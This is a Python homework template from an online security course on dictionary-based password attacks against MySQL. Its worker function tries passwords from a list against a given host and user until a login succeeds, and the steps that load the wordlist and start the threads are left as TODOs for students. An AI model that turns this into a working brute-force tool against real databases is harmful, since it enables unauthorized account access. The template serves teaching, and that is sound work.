"""
Filename: password_cracker.py
Title: M4_Hwk_1
Description: Exploring Dictionary-Based Password Attacks in MySQL
Author: Colorado Online
Student Name: [Enter your full name here]
Disclaimer: 
    
    The code and instructions provided are intended solely for educational purposes. They are designed to help learners understand security concepts and practices in a controlled, academic environment.

    Do not use this code or any related techniques to perform penetration testing or security assessments on production systems, live environments, or systems under active development without proper authorization.

    The instructor and course facilitators are not responsible for any misuse of the materials or any consequences resulting from unauthorized testing or deployment.
"""

# import mysql.connector
# from mysql.connector import Error
import pymysql
import sys
import time
import threading

# Prompt user for database connection details
host = input("Host: ")
port = input("Port: ")
database = input("Database: ")
user = input("User: ")
num_threads = int(input("#threads: "))

# Start timing
start_time = time.time()

# Shared flag to indicate if password was found
found = threading.Event()

# Thread line of execution code
def run(passwords):
    thread_name = threading.current_thread().name
    count = 0
    for password in passwords:
        count += 1
        if count % 100000 == 0: 
            print(f'thread {thread_name} processed {count} passwords so far...')
        if found.is_set():
            return
        try:
            connection = pymysql.connect(
                host=host,
                port=int(port),
                user=user,
                password=password,
                database=database
            )
            found.set()
            elapsed = time.time() - start_time
            minutes = int(elapsed // 60)
            seconds = int(elapsed % 60)
            print(f"✅ Successfully connected using password: {password}")
            print(f"⏱️ Time taken: {minutes} minutes and {seconds} seconds")
            connection.close()
            return password
        except pymysql.MySQLError:
            pass
        except ValueError as ex: 
            print(ex)
    return None

# TODO: Read passwords from the dictionary file
print('Reading passwords from dictionary...')
passwords = []

# TODO: Start num_threads threads, each assigned an equally sized slice of the password list to test


# TODO: Prevent the main thread to end


